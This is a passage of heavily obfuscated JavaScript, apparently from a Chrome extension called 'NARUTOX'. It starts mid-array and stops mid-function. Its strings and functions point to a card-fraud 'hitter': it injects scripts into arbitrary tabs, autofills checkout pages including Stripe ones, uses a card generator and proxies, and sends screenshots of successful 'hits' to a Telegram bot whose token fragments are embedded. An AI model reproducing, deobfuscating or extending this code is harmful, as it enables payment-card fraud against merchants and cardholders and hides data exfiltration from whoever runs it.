        'oOlRu',
        'ARUTOX\x20✨',
        'vOlja',
        'enshot\x20sen',
        'declarativ',
        'Toggle\x20fai',
        'RCE_OPEN_P',
        'OTP\x20send\x20f',
        'rator-over',
        'includes',
        '.card-gene',
        'yPJwt',
        'cbjXn',
        'lay',
        '\x20verificat',
        'Telegram\x20o',
        'MLXWF',
        'ent',
        'vided',
        'find',
        'uEMhV',
        'Telegram\x20O',
        'rel',
        'BEupU',
        'ion\x20screen',
        'createDocu',
        'getElement',
        'onConnect',
        'dons',
        'url',
        'IP\x20check\x20r',
        'scripting',
        'opmTc',
        'Aknvt',
        'https://if',
        'syvek',
        'VPSLQ',
        'bmvQF',
        'RCxVs',
        'ard',
        'EAHWC',
        'onload',
        'ppRom',
        'storage',
        'NARUTOX_OP',
        '/sendDocum',
        'port',
        'userChatId',
        'NARUTOX_PR',
        'StXkv',
        'NgOiM',
        'ObxAI',
        'caption',
        'efault-pfp',
        'CTIVE_TAB',
        ':AAGzi25HU',
        'NARUTOX_cu',
        'QqkKA',
        'OlBRv',
        '||api.stri',
        'ktRBj',
        '_last_stat',
        'GZivG',
        'startsWith',
        'value',
        'singleProx',
        'UjHFe',
        'microsofte',
        'size',
        'AkxRB',
        'code',
        'tor',
        'update',
        'ltvKI',
        '\x0a\x0aUse\x20this',
        'Owner\x20chat',
        'onChanged',
        'NVqAh',
        'dLPLd',
        'min',
        'readAsData',
        'gDnmg',
        'gle.com/we',
        'giZJZ',
        'HwMhw',
        'Chrome\x20pro',
        'ER_TEST_SC',
        'Owner\x20bot\x20',
        'jpeg',
        'iJfYC',
        'pe.com/',
        'bHZKh',
        'ById',
        'ELiiC',
        'set',
        'Ocyfy',
        'AgICz',
        'khMbS',
        'follow',
        'lTKjj',
        'action',
        'wkAio',
        'CATMG',
        'rLQKD',
        'ing',
        'appendChil',
        'ed\x20HTTP\x20',
        'OgWOT',
        'User\x20deliv',
        'https://pi',
        'xQLzk',
        'DLoAF',
        'length',
        'icons/icon',
        'tAtuG',
        'disconnect',
        'at.\x20Use\x20nu',
        'ptPKg',
        'CbvIy',
        'ccess.png',
        '?format=js',
        'aFOBA',
        'ZTRZP',
        'soxLz',
        'mIgeR',
        'edge://',
        'i64.ipify.',
        'fixed_serv',
        'LXUne',
        'jtAwO',
        'JExfJ',
        'CdbOA',
        'data-luis-',
        '</code>\x0a\x0a<',
        '=json',
        'sObgO',
        'gihCr',
        'FJdYk',
        'KDNqW',
        'ybiNu',
        'catch',
        'pnsai',
        'reenshot\x20d',
        'isInteger',
        'bjFjj',
        'Connected\x20',
        'split',
        'VtniA',
        'BpPXs',
        'HTTP\x20',
        'volume',
        'GCdsP',
        '/sendPhoto',
        'Hp8DQa0qK5',
        'CqwHx',
        'NKcBU',
        'jezyS',
        'NX-',
        'no-store',
        'chrome.goo',
        'script/inj',
        'eturned\x20no',
        'epalive',
        'CIKiP',
        'uIIWo',
        '4|3|1|0|2',
        'hzckO',
        '</code>',
        'ssoxi',
        'OeNZc',
        'xyOpo',
        'idXnJ',
        'isProxy',
        'testOnly',
        '\x20a\x20new\x20cod',
        'Owner\x20test',
        'KhspT',
        'vNUNk',
        'No\x20state\x20r',
        'kocBn',
        'ZsvIS',
        'status',
        'DxOXs',
        '\x20IP',
        'User\x20ID:\x20<',
        'lHTHv',
        'UQBTo',
        'isRunning',
        'open-faile',
        '11eahZmD',
        'label',
        'FAlfP',
        'UwqTC',
        'fallbackPr',
        'Owner\x20tele',
        'TnOuZ',
        'wDAtM',
        'xelx.eu.cc',
        '\x20browser\x20c',
        'esponse\x20fr',
        'DTZcY',
        'WzUNd',
        '_at',
        'then',
        'EhWOu',
        'dQyaB',
        'replace',
        'dge.micros',
        'omit',
        'fkrNA',
        'MoKlB',
        'cRbot',
        'h\x20this\x20pro',
        'NARUTOX_tg',
        'aWDHI',
        'postMessag',
        'gEGbl',
        'HTTP\x20works',
        'Proxy\x20test',
        'dDHte',
        '15789810eZZAQO',
        'captureVis',
        'StdKC',
        'oYdck',
        'about:',
        'message',
        'onDisconne',
        'settings',
        'json',
        'MRRVb',
        'ZvddW',
        'xluKQ',
        'HORIZATION',
        'legram\x20Cha',
        'mKYes',
        'WHUdl',
        'GGLE_AUTOS',
        'send\x20faile',
        'mode',
        'KAAvS',
        'trXcT',
        'TjffA',
        'ofill.js',
        '\x20ID.',
        'RDGnc',
        'IDSao',
        'MgttN',
        '🔐\x20<b>NARUT',
        'stom_name',
        'hot\x20captur',
        'top',
        'eLxSN',
        'unavailabl',
        'ZyoJF',
        'join',
        'XPMjW',
        'No\x20respons',
        'nqijf',
        'ccess.jpg',
        'dLclb',
        'luisHitter',
        'OupbW',
        'WpTmA',
        'tYNBy',
        'ebWcO',
        'IHDGu',
        'gsSSD',
        'TieHb',
        'chrome://',
        'UpXaj',
        'toString',
        'kqckl',
        '6252975ZdZmqI',
        'eQPgd',
        'BlQvc',
        'secYH',
        'AUTOSUBMIT',
        'kKLot',
        'ULIah',
        'Proxy\x20disc',
        '_user_ss',
        ',\x20but\x20HTTP',
        'qCXFG',
        'irst',
        'PLAY_CUSTO',
        'failed',
        'RNMrw',
        'i>Expires\x20',
        '497uCczew',
        'PtWxV',
        'EN_PANEL',
        'tabId',
        'rMbeR',
        'tab',
        '128.png',
        'DFJvu',
        'tCvZf',
        'bYCXz',
        '\x22NARUTOX-d',
        'bOcsA',
        'QkCZN',
        'XhteX',
        'cbRCq',
        'P_VERIFY',
        'string',
        'RwlIE',
        'fXiFg',
        'VXUsE',
        'rUMZk',
        'BtzsB',
        'qySxm',
        '\x20/\x20',
        'jqwhT',
        'jXGlJ',
        'bstore',
        'qPiuD',
        '&gt;',
        'ers',
        'sessionLab',
        'match',
        'rror',
        'NARUTOX_to',
        'bQKlN',
        'realm',
        'IOANN',
        'script/aut',
        'disablePre',
        'proxyForHt',
        'ymyra',
        'HeRzn',
        'HTML',
        'sOePk',
        'tps',
        'end\x20failed',
        't\x20ID',
        'ive\x20sessio',
        'gjarh',
        'ihmPu',
        'pjzGO',
        'VNDZF',
        'TELEGRAM_S',
        'gplqF',
        'HTfvG',
        'onAuthRequ',
        'P_STATUS',
        'inject',
        'ould\x20not\x20c',
        'niinf',
        'ur\x20NarutoX',
        'view',
        'LmRHq',
        'rNrfr',
        'ired',
        'VPtAO',
        'onloadend',
        'tQzan',
        'dHAQf',
        'success',
        'bkzRo',
        'getURL',
        'HqnNi',
        'OTP\x20verify',
        'NI_TOGGLE_',
        'om\x20checkou',
        'ed\x20from\x20ch',
        'config.co/',
        'fWXNy',
        'VOOgB',
        'rxbyC',
        'insertCSS',
        'micRules',
        'isxjb',
        'vyaFc',
        'ession:</b',
        'pUlhL',
        'gGOIc',
        'rBsxt',
        '</b>\x0a\x0a<b>S',
        'BACK',
        'Invalid\x20Ch',
        'dbCHJ',
        'ANEL',
        'gkAIR',
        'tpmck',
        'nbuoW',
        '✨\x20HIT\x20SS\x20N',
        'TnNsG',
        'Uwfcl',
        'SDOrd',
        'nYSIu',
        'HTTP',
        'tFKYl',
        'NARURO_OWN',
        'uCMYT',
        'onAlarm',
        'ROUND_MUSI',
        'UEoll',
        'iUEOV',
        'raw',
        'tJwQK',
        'Play\x20succe',
        've_proxies',
        '<all_urls>',
        'ZSbzt',
        'RodVv',
        'dmNmq',
        'iSNjj',
        'rxzdq',
        'chatId',
        'SS_SOUND_O',
        'QDqog',
        'POST',
        'Proxy\x20chec',
        '_user_id',
        'OXFlv',
        'applicatio',
        'verifiedAt',
        'script/con',
        'MkTGG',
        'toLowerCas',
        'Send\x20OTP\x20f',
        'lfsIk',
        '.ipify.org',
        'No\x20screens',
        'toUpperCas',
        'NARUTOX-ke',
        'FaLGG',
        'MAIN',
        'OXY_DISCON',
        'mLyMH',
        'CnGlo',
        'http',
        'offscreen.',
        'sDzLY',
        'figured',
        'onProxyErr',
        'JCeyt',
        'HAWLm',
        'KGOiA',
        'IT_STATE',
        'sic_data',
        'OWlpV',
        'asSGQ',
        'xnPgh',
        'ZYibI',
        '1428495NVlfRJ',
        'local',
        'OXY_STATUS',
        '\x20failed',
        'NruYm',
        'host',
        'panel.html',
        'Invalid\x20Te',
        'verified',
        'api.com/js',
        'LKaqx',
        'xmxWC',
        'HmlXF',
        's\x20in\x20Chrom',
        'NARUTOX_la',
        'xyeCa',
        'parse_mode',
        'name',
        'YEirQ',
        'live',
        'ge\x20send\x20fa',
        'p_verified',
        'SlCWg',
        'HfwCq',
        'newValue',
        'cjlTi',
        'Ncokh',
        'executeScr',
        'User\x20messa',
        'abort',
        'IjdKM',
        'ZtIep',
        'Single\x20act',
        'anYUn',
        'UEkcb',
        'OWbMi',
        'COPY_TO_CL',
        'BUHON',
        'challenger',
        'qaYOB',
        'floor',
        'annot\x20open',
        'delete',
        'AsDUG',
        'OTP\x20expire',
        'ension://',
        'add',
        'gaIij',
        'KgmjA',
        'jThNF',
        'ckout\x20tab',
        'p_session_',
        'AUDIO_PLAY',
        'Styles',
        '_last_ts',
        'png',
        'vqPxU',
        'test',
        'Proxy\x20was\x20',
        'mdppV',
        'VywEG',
        'skipClipbo',
        'KRyjE',
        'noDownload',
        'HOfqH',
        'descriptio',
        'Ulsix',
        'gram\x20send\x20',
        'boolean',
        'euKUl',
        'ELMkc',
        'expiresAt',
        'tcLrS',
        'UQKUm',
        'connectedA',
        'wGyGW',
        'dnSoB',
        'slice',
        'username',
        'GBlQP',
        'P_LOGOUT',
        'signal',
        'ld\x20not\x20bro',
        'ZkHjW',
        'MWTeQ',
        'VzPcU',
        'ecker,\x20but',
        'random',
        'alarms',
        'Wrong\x20OTP\x20',
        'script/sto',
        '165490TxQOoJ',
        'get',
        'windows',
        'yRHNX',
        'P_SEND',
        'Cvitw',
        'meta[name=',
        'ded',
        'enshot\x20tes',
        'offscreen',
        'xy\x20(',
        'Invalid\x20pr',
        'bAtfe',
        'script[',
        'ENqHI',
        'hAkAi',
        'reTGC',
        'BLwQq',
        'euMKU',
        'chat_id',
        'Ooczek',
        'iYoVX',
        'script[src',
        'd.\x20Request',
        'i.ipify.or',
        'CAPTURE_SC',
        'Vlfip',
        'blob',
        'ful.',
        'trol',
        'at\x20ID\x20conn',
        'wse\x20throug',
        'n\x20only</i>',
        'true',
        'IirbM',
        'html',
        'getPlatfor',
        'NamPx',
        'us\x20failed',
        'zzBmm',
        'ignoreCool',
        'VghXD',
        'ker\x20return',
        'ZesZx',
        '</code>\x0a<b',
        'active',
        'cGYsv',
        '4xHIRrh',
        'onerror',
        'photo',
        'OFFSCREEN_',
        'i.telegram',
        'hSGmY',
        'cu11nbLPeP',
        'Invalid\x20sc',
        'NARUTOX_li',
        'qaiNW',
        'ation\x20requ',
        'FriLo',
        'wXDyy',
        'Proxy\x20conn',
        'SgbKl',
        'mUrKR',
        'GET',
        'vVaHW',
        'down',
        'code>',
        'QmqwN',
        'TlEop',
        'k\x20failed',
        'rIorN',
        'S\x20browsing',
        'NARUTOX_FO',
        'push',
        'HUrur',
        'hgruJ',
        'attachScre',
        'levelOfCon',
        'ment',
        'document',
        'TP\x20verific',
        'aNRMJ',
        'mZmuE',
        'OXY_TEST',
        'head',
        '&#39;',
        'ggle_auto_',
        'lrxNZ',
        'CaPyb',
        'ERIXV',
        'bdYNh',
        'CHFyb',
        'uest',
        'webRequest',
        'WOqjo',
        '8206978592',
        'GozcK',
        'eNetReques',
        'BBqFs',
        'zfbRh',
        'reason',
        'fatal',
        'BFEXc',
        'ohLIA',
        'DeLFz',
        'OXbfm',
        'UeyoZ',
        '2582IIZchb',
        'rKoCZ',
        'emzBF',
        'Invalid\x20ta',
        'download',
        'STOP_BACKG',
        'ect.js',
        'GxBMR',
        'no-active-',
        'ycykG',
        '\x20ID\x20is\x20inv',
        'JUmly',
        'ZgrOs',
        'NARUTOX_OT',
        'iYhNi',
        '12uHOWUh',
        'UBREx',
        'UrGJX',
        'oft.com/ad',
        '_last_erro',
        'GqSLP',
        'no-cache',
        'iGKSl',
        'qIlUZ',
        'timed\x20out',
        'hitter',
        'T_AUTOSUBM',
        'link',
        'xy\x20API\x20is\x20',
        'https://ap',
        'k\x20timed\x20ou',
        'czxij',
        'updateDyna',
        'yDVDX',
        'boRgn',
        '=query',
        'eNLUS',
        '_forward_e',
        'format',
        'vRezg',
        '\x20most\x20site',
        'zjOBU',
        'tive_proxy',
        'st_proxy_e',
        'Zkbfa',
        'QNgoT',
        'WTgSa',
        'UePZX',
        'uTMFt',
        'stylesheet',
        'icon',
        'NYTWg',
        'enshot',
        'connected',
        'OXY_CONNEC',
        'isFinite',
        'image/png',
        'rGafs',
        'AYpiq',
        'bJjwI',
        'qpUdW',
        'NARUTOX_ac',
        'QhVGf',
        'ists',
        'AYIrI',
        'now',
        '3508320gkcvtj',
        'onStartup',
        'onClicked',
        'jtKlu',
        'miDYS',
        'son',
        'RUAjn',
        'NARUTOX_',
        'PLAY_SUCCE',
        'xWqmd',
        'aZrHB',
        'XPsSn',
        'alid',
        'styles.css',
        'vxkUG',
        'sendMessag',
        'hat\x20ID\x20pro',
        'iAlxM',
        'ss\x20sound\x20n',
        'trim',
        'oxy\x20format',
        'p_chat_id',
        'gynDY',
        'jwvae',
        'GTlFt',
        'EN_PANEL_A',
        'nXHRY',
        'autofill',
        'max',
        'vEuzA',
        '_nx=',
        'NECT',
        '>Code:</b>',
        'kfeLW',
        'jpdrb',
        'AMAAq',
        'ved_id',
        'force',
        'sdeGk',
        'remove',
        'STOP_CUSTO',
        'led',
        'onnect\x20fai',
        'reverse',
        'RMYou',
        'grqbh',
        'proxy',
        'nqSTU',
        'MCNYb',
        'EGodQ',
        '.org/bot',
        'addListene',
        'downloads',
        'Name:\x20<cod',
        'wlPHq',
        'uarFT',
        '?proxy=',
        'PLAY_BACKG',
        'FETCH_IMAG',
        '&lt;',
        'No\x20valid\x20C',
        'aEGCQ',
        'e\x20from\x20che',
        'PING',
        'otificatio',
        'styles',
        'WJaYv',
        'DHtPj',
        'OxZGQ',
        '2265102PqDyCU',
        'details',
        'END',
        'yuWby',
        'photo\x20send',
        'nabled',
        'ement',
        'qhyAb',
        'SrpHm',
        'content-ty',
        'SS_SOUND',
        'imYWS',
        'Proxy\x20stat',
        'xbBvP',
        'eenshot\x20te',
        'qprQr',
        'toggle-err',
        'toISOStrin',
        'https',
        'query',
        'OX\x20OTP\x20AUT',
        'clear',
        'filter',
        'jBQgb',
        'vRzxf',
        'Ecffi'
    ];
    _0x233d = function () {
        return _0x6f10c2;
    };
    return _0x233d();
}
async function ensureTopContentScript(_0xe9a34f) {
    const _0x44f5b9 = _0x5a41ce, _0x50a097 = { 'Cvitw': _0x44f5b9(0x107) + _0x44f5b9(0x318) };
    try {
        return await chrome[_0x44f5b9(0x375)][_0x44f5b9(0x13e) + _0x44f5b9(0x320)]({
            'target': {
                'tabId': _0xe9a34f,
                'allFrames': ![]
            },
            'files': [_0x50a097[_0x44f5b9(0x183)]]
        }), !![];
    } catch (_0x57fa65) {
        return ![];
    }
}
async function injectMainWorldScripts(_0x17318f) {
    const _0x357582 = _0x5a41ce, _0x298eff = {
            'jtAwO': function (_0xd17440) {
                return _0xd17440();
            },
            'qCXFG': function (_0x2feba3, _0x22f59f) {
                return _0x2feba3 >= _0x22f59f;
            },
            'BlQvc': _0x357582(0x360) + _0x357582(0x35e) + _0x357582(0x363),
            'rxbyC': function (_0x3838b0, _0x5a0050) {
                return _0x3838b0(_0x5a0050);
            },
            'ZyoJF': _0x357582(0x1c6) + _0x357582(0x35c) + _0x357582(0xe3),
            'kKiXX': _0x357582(0x184) + _0x357582(0x90) + _0x357582(0x38b) + '\x22]',
            'hzckO': _0x357582(0x30b),
            'MoKlB': _0x357582(0x2e4) + _0x357582(0x2dd),
            'czxij': function (_0x1829c8) {
                return _0x1829c8();
            },
            'HwMhw': function (_0x4add89, _0x588ee7, _0x2e2512) {
                return _0x4add89(_0x588ee7, _0x2e2512);
            },
            'UQKUm': _0x357582(0x238),
            'XPMjW': _0x357582(0x111),
            'Vcxrb': _0x357582(0x17d) + _0x357582(0x2a0),
            'ohLIA': _0x357582(0xab) + _0x357582(0x448),
            'ENqHI': _0x357582(0x3f6) + _0x357582(0x1ef),
            'oOlRu': _0x357582(0x3c7) + _0x357582(0x8c)
        };
    try {
        await chrome[_0x357582(0x375)][_0x357582(0xd7)]({
            'target': {
                'tabId': _0x17318f,
                'allFrames': ![]
            },
            'files': [_0x298eff[_0x357582(0x16c)]]
        });
    } catch (_0x3aec32) {
    }
    try {
        await chrome[_0x357582(0x375)][_0x357582(0x13e) + _0x357582(0x320)]({
            'target': {
                'tabId': _0x17318f,
                'allFrames': ![]
            },
            'world': _0x298eff[_0x357582(0x455)],
            'files': [
                _0x298eff[_0x357582(0x292)],
                _0x298eff[_0x357582(0x1e5)],
                _0x298eff[_0x357582(0x18c)]
            ]
        });
    } catch (_0xc2f9f4) {
    }
    try {
        await chrome[_0x357582(0x375)][_0x357582(0x13e) + _0x357582(0x320)]({
            'target': {
                'tabId': _0x17318f,
                'allFrames': ![]
            },
            'world': _0x298eff[_0x357582(0x455)],
            'args': [chrome[_0x357582(0x2f1)][_0x357582(0xcd)](_0x298eff[_0x357582(0x356)])],
            'func': _0x17320a => {
                const _0x254f73 = _0x357582, _0x4d6c6e = { 'UjHFe': _0x298eff[_0x254f73(0x453)] };
                try {
                    if (!document[_0x254f73(0x2d6) + _0x254f73(0x39d)](_0x298eff[_0x254f73(0x2d8)])) {
                        const _0x5ab11c = document[_0x254f73(0x2a5) + _0x254f73(0x367)](_0x298eff[_0x254f73(0x3fc)]);
                        _0x5ab11c[_0x254f73(0x134)] = _0x298eff[_0x254f73(0x428)], _0x5ab11c[_0x254f73(0x31c)] = _0x17320a, (document[_0x254f73(0x1d2)] || document[_0x254f73(0x2eb) + _0x254f73(0x276)])[_0x254f73(0x3bf) + 'd'](_0x5ab11c);
                    }
                    const _0x1d1b88 = () => {
                        const _0x219622 = _0x254f73;
                        window[_0x219622(0x42d) + 'e']({ 'type': _0x4d6c6e[_0x219622(0x398)] }, '*');
                    };
                    _0x298eff[_0x254f73(0x208)](_0x1d1b88);
                    let _0x539a68 = 0xd0a + -0x9 * -0x125 + -0x1757;
                    const _0x545bfc = _0x298eff[_0x254f73(0x3aa)](setInterval, () => {
                        const _0x4cf6eb = _0x254f73;
                        _0x298eff[_0x4cf6eb(0x3d7)](_0x1d1b88), _0x539a68 += -0x12e5 + -0x2b * -0xc1 + -0x1 * 0xd85, (_0x298eff[_0x4cf6eb(0x80)](_0x539a68, 0x1917 * -0x1 + 0xddc + 0xb59) || document[_0x4cf6eb(0x2d6) + _0x4cf6eb(0x39d)](_0x298eff[_0x4cf6eb(0x78)])) && _0x298eff[_0x4cf6eb(0xd6)](clearInterval, _0x545bfc);
                    }, 0xe94 + 0x1cfa * 0x1 + -0x89e * 0x5);
                } catch (_0x1b9f27) {
                }
            }
        });
    } catch (_0x1825c6) {
    }
}
async function injectOpenPanelBridge(_0x487d6f) {
    const _0x59b870 = _0x5a41ce, _0x2a986b = {
            'tCvZf': _0x59b870(0x45a) + _0x59b870(0x158),
            'YEirQ': _0x59b870(0x204),
            'dmNmq': _0x59b870(0x21a),
            'ZvddW': _0x59b870(0x184) + _0x59b870(0x90) + _0x59b870(0x38b) + '\x22]',
            'cyiXb': _0x59b870(0x30b),
            'OupbW': _0x59b870(0x2e4) + _0x59b870(0x2dd),
            'DTZcY': function (_0x956bd7) {
                return _0x956bd7();
            },
            'qtkYX': function (_0x4f71d7, _0x256e2b) {
                return _0x4f71d7 && _0x256e2b;
            },
            'wUpfh': _0x59b870(0x34a),
            'NdvJn': _0x59b870(0x19f),
            'IIWea': _0x59b870(0x1c6) + _0x59b870(0x35c) + _0x59b870(0xe3),
            'ymyra': function (_0x33662a, _0x3ee9f1) {
                return _0x33662a >= _0x3ee9f1;
            },
            'iSNjj': _0x59b870(0x360) + _0x59b870(0x35e) + _0x59b870(0x363),
            'CIKiP': function (_0x31287d, _0x9691a8) {
                return _0x31287d(_0x9691a8);
            },
            'uEMhV': function (_0xe35ea8, _0x2b4333, _0x571e5d) {
                return _0xe35ea8(_0x2b4333, _0x571e5d);
            },
            'ELMkc': _0x59b870(0x3da) + _0x59b870(0x202),
            'WJaYv': function (_0x235ff4) {
                return _0x235ff4();
            },
            'gaIij': function (_0x549ce2, _0x55ac05) {
                return _0x549ce2 !== _0x55ac05;
            },
            'Vlfip': function (_0x2ad7b4) {
                return _0x2ad7b4();
            },
            'Uwfcl': function (_0x18ecb7) {
                return _0x18ecb7();
            },
            'jBQgb': _0x59b870(0x238),
            'fkrNA': _0x59b870(0x3c7) + _0x59b870(0x8c),
            'DLoAF': _0x59b870(0x17d) + _0x59b870(0x2a0),
            'qprQr': _0x59b870(0xab) + _0x59b870(0x448),
            'Ecffi': _0x59b870(0x3f6) + _0x59b870(0x1ef)
        };
    try {
        await chrome[_0x59b870(0x375)][_0x59b870(0x13e) + _0x59b870(0x320)]({
            'target': {
                'tabId': _0x487d6f,
                'allFrames': ![]
            },
            'args': [{
                    'styles': chrome[_0x59b870(0x2f1)][_0x59b870(0xcd)](_0x2a986b[_0x59b870(0x287)]),
                    'icon': chrome[_0x59b870(0x2f1)][_0x59b870(0xcd)](_0x2a986b[_0x59b870(0x427)]),
                    'storage': chrome[_0x59b870(0x2f1)][_0x59b870(0xcd)](_0x2a986b[_0x59b870(0x3c5)]),
                    'autofill': chrome[_0x59b870(0x2f1)][_0x59b870(0xcd)](_0x2a986b[_0x59b870(0x27f)]),
                    'inject': chrome[_0x59b870(0x2f1)][_0x59b870(0xcd)](_0x2a986b[_0x59b870(0x289)])
                }],
            'func': _0x4a1a47 => {
                const _0x419c97 = _0x59b870, _0x24d1cf = {
                        'dzcrF': _0x2a986b[_0x419c97(0x30d)],
                        'wGpzu': function (_0x5752af) {
                            const _0x53a5af = _0x419c97;
                            return _0x2a986b[_0x53a5af(0x41e)](_0x5752af);
                        },
                        'dbCHJ': function (_0x59b730, _0x12d09a) {
                            const _0x18047f = _0x419c97;
                            return _0x2a986b[_0x18047f(0xae)](_0x59b730, _0x12d09a);
                        },
                        'TnNsG': _0x2a986b[_0x419c97(0xfc)],
                        'xQLzk': function (_0x35b8bc, _0x1d856f) {
                            const _0xa0c40c = _0x419c97;
                            return _0x2a986b[_0xa0c40c(0x3f9)](_0x35b8bc, _0x1d856f);
                        },
                        'NPBNs': function (_0x3a74d3, _0x5d601e) {
                            const _0x30fbb6 = _0x419c97;
                            return _0x2a986b[_0x30fbb6(0x3f9)](_0x3a74d3, _0x5d601e);
                        },
                        'CqwHx': function (_0x4e0ee7, _0x2b298c) {
                            const _0x368dcd = _0x419c97;
                            return _0x2a986b[_0x368dcd(0x3f9)](_0x4e0ee7, _0x2b298c);
                        },
                        'kjjPy': function (_0x380b8e, _0x4072a2, _0x2740bc) {
                            const _0x54e164 = _0x419c97;
                            return _0x2a986b[_0x54e164(0x36a)](_0x380b8e, _0x4072a2, _0x2740bc);
                        },
                        'zjOBU': _0x2a986b[_0x419c97(0x169)],
                        'CkNUv': function (_0x36ed79) {
                            const _0x6fd7f0 = _0x419c97;
                            return _0x2a986b[_0x6fd7f0(0x26d)](_0x36ed79);
                        }
                    };
                try {
                    if (_0x2a986b[_0x419c97(0x152)](window[_0x419c97(0x450)], window))
                        return;
                    const _0x15867b = () => {
                            const _0x512083 = _0x419c97;
                            if (document[_0x512083(0x370) + _0x512083(0x3b2)](_0x2a986b[_0x512083(0x8e)]))
                                return;
                            const _0x174283 = document[_0x512083(0x2a5) + _0x512083(0x367)](_0x2a986b[_0x512083(0x135)]);
                            _0x174283['id'] = _0x2a986b[_0x512083(0x8e)], _0x174283[_0x512083(0x36c)] = _0x2a986b[_0x512083(0xfb)], _0x174283[_0x512083(0x300)] = _0x4a1a47[_0x512083(0x26c)], (document[_0x512083(0x1d2)] || document[_0x512083(0x2eb) + _0x512083(0x276)])[_0x512083(0x3bf) + 'd'](_0x174283);
                        }, _0x9f695f = () => {
                            const _0x3f4dc6 = _0x419c97;
                            if (document[_0x3f4dc6(0x2d6) + _0x3f4dc6(0x39d)](_0x2a986b[_0x3f4dc6(0x43c)]))
                                return;
                            const _0x3377e9 = document[_0x3f4dc6(0x2a5) + _0x3f4dc6(0x367)](_0x2a986b[_0x3f4dc6(0x2c1)]);
                            _0x3377e9[_0x3f4dc6(0x134)] = _0x2a986b[_0x3f4dc6(0x45b)], _0x3377e9[_0x3f4dc6(0x31c)] = _0x4a1a47[_0x3f4dc6(0x21b)], (document[_0x3f4dc6(0x1d2)] || document[_0x3f4dc6(0x2eb) + _0x3f4dc6(0x276)])[_0x3f4dc6(0x3bf) + 'd'](_0x3377e9);
                        }, _0x25b484 = (_0x398fa9, _0xc7ddc2) => new Promise(_0xbc1c55 => {
                            const _0x571eb8 = _0x419c97, _0xb3d032 = {
                                    'nqijf': function (_0x204516) {
                                        const _0x1d0ef6 = _0x2847;
                                        return _0x2a986b[_0x1d0ef6(0x41e)](_0x204516);
                                    }
                                };
                            let _0x1716d9 = document[_0x571eb8(0x2d6) + _0x571eb8(0x39d)](_0x571eb8(0x194) + '=\x22' + _0x398fa9 + '\x22]');
                            _0x2a986b[_0x571eb8(0x294)](!_0x1716d9, _0xc7ddc2) && (_0x1716d9 = document[_0x571eb8(0x2d6) + _0x571eb8(0x39d)](_0x571eb8(0x18b) + _0xc7ddc2 + ']'));
                            if (_0x1716d9) {
                                _0x2a986b[_0x571eb8(0x41e)](_0xbc1c55);
                                return;
                            }
                            const _0xc36ef = document[_0x571eb8(0x2a5) + _0x571eb8(0x367)](_0x2a986b[_0x571eb8(0x2cc)]);
                            _0xc36ef[_0x571eb8(0x2fc)] = _0x398fa9, _0xc7ddc2 && _0xc36ef[_0x571eb8(0x2d3) + 'te'](_0xc7ddc2, _0x2a986b[_0x571eb8(0x2ed)]), _0xc36ef[_0x571eb8(0x37f)] = () => {
                                const _0x3c5069 = _0x571eb8;
                                _0xc36ef[_0x3c5069(0x252)](), _0xb3d032[_0x3c5069(0x457)](_0xbc1c55);
                            }, _0xc36ef[_0x571eb8(0x1ae)] = () => _0xbc1c55(), (document[_0x571eb8(0x1d2)] || document[_0x571eb8(0x2eb) + _0x571eb8(0x276)])[_0x571eb8(0x3bf) + 'd'](_0xc36ef);
                        }), _0x22c6db = () => {
                            const _0x3c2feb = _0x419c97;
                            window[_0x3c2feb(0x42d) + 'e']({ 'type': _0x24d1cf[_0x3c2feb(0x2b5)] }, '*');
                        };
                    _0x2a986b[_0x419c97(0x198)](_0x15867b), _0x2a986b[_0x419c97(0xe9)](_0x9f695f), ((async () => {
                        const _0x5214ed = _0x419c97;
                        await _0x24d1cf[_0x5214ed(0x2e2)](_0x25b484, _0x4a1a47[_0x5214ed(0x381)]), await _0x24d1cf[_0x5214ed(0x3f0)](_0x25b484, _0x4a1a47[_0x5214ed(0x246)]), await _0x24d1cf[_0x5214ed(0x2e1)](_0x25b484, _0x4a1a47[_0x5214ed(0xbf)], _0x24d1cf[_0x5214ed(0x212)]), _0x24d1cf[_0x5214ed(0x2ee)](_0x22c6db);
                        let _0x1f6654 = -0x21e4 + -0x913 + 0x1 * 0x2af7;
                        const _0x121973 = _0x24d1cf[_0x5214ed(0x2e1)](setInterval, () => {
                            const _0x5965c9 = _0x5214ed;
                            _0x24d1cf[_0x5965c9(0x2d4)](_0x22c6db), _0x1f6654 += -0x1a5 * 0x11 + -0x68a + -0x170 * -0x18, (_0x24d1cf[_0x5965c9(0xe2)](_0x1f6654, 0x963 * -0x3 + -0x2406 + -0x117 * -0x3b) || document[_0x5965c9(0x2d6) + _0x5965c9(0x39d)](_0x24d1cf[_0x5965c9(0xe8)])) && _0x24d1cf[_0x5965c9(0x3c4)](clearInterval, _0x121973);
                        }, -0x1b8d + -0x1 * -0x2327 + -0x722);
                    })());
                } catch (_0x1864d4) {
                }
            }
        });
    } catch (_0x41cf53) {
    }
}
async function openPanelForTab(_0x3f2dbf) {
    const _0x14a9c1 = _0x5a41ce, _0x1b3553 = {
            'bYCXz': function (_0x492289, _0x3bd40c) {
                return _0x492289(_0x3bd40c);
            },
            'MkTGG': function (_0x4ec303, _0xb74392) {
                return _0x4ec303(_0xb74392);
            },
            'jpdrb': function (_0x53af98, _0x5225e7) {
                return _0x53af98(_0x5225e7);
            },
            'ycykG': function (_0x232051, _0x5347d2) {
                return _0x232051(_0x5347d2);
            },
            'jqwhT': function (_0x342e4e, _0x3023cc) {
                return _0x342e4e(_0x3023cc);
            },
            'kqckl': function (_0xaa3be8, _0xfd8bb0) {
                return _0xaa3be8(_0xfd8bb0);
            },
            'NpCGD': function (_0x227b6f, _0x1b3163) {
                return _0x227b6f(_0x1b3163);
            }
        };
    if (!_0x3f2dbf || !_0x3f2dbf['id'])
        return ![];
    if (!_0x3f2dbf[_0x14a9c1(0x373)])
        return ![];
    if (_0x1b3553[_0x14a9c1(0x8f)](isRestrictedTabUrl, _0x3f2dbf[_0x14a9c1(0x373)]))
        return ![];
    const _0xe0415d = await _0x1b3553[_0x14a9c1(0x108)](tryOpenPanelViaMessage, _0x3f2dbf['id']);
    if (_0xe0415d || await _0x1b3553[_0x14a9c1(0x24d)](hasPanelOverlay, _0x3f2dbf['id']))
        return !![];
    await _0x1b3553[_0x14a9c1(0x8f)](ensureTopContentScript, _0x3f2dbf['id']);
    const _0xc58a30 = await _0x1b3553[_0x14a9c1(0x1f2)](tryOpenPanelViaMessage, _0x3f2dbf['id']);
    if (_0xc58a30 || await _0x1b3553[_0x14a9c1(0x9e)](hasPanelOverlay, _0x3f2dbf['id']))
        return !![];
    await _0x1b3553[_0x14a9c1(0x75)](injectMainWorldScripts, _0x3f2dbf['id']);
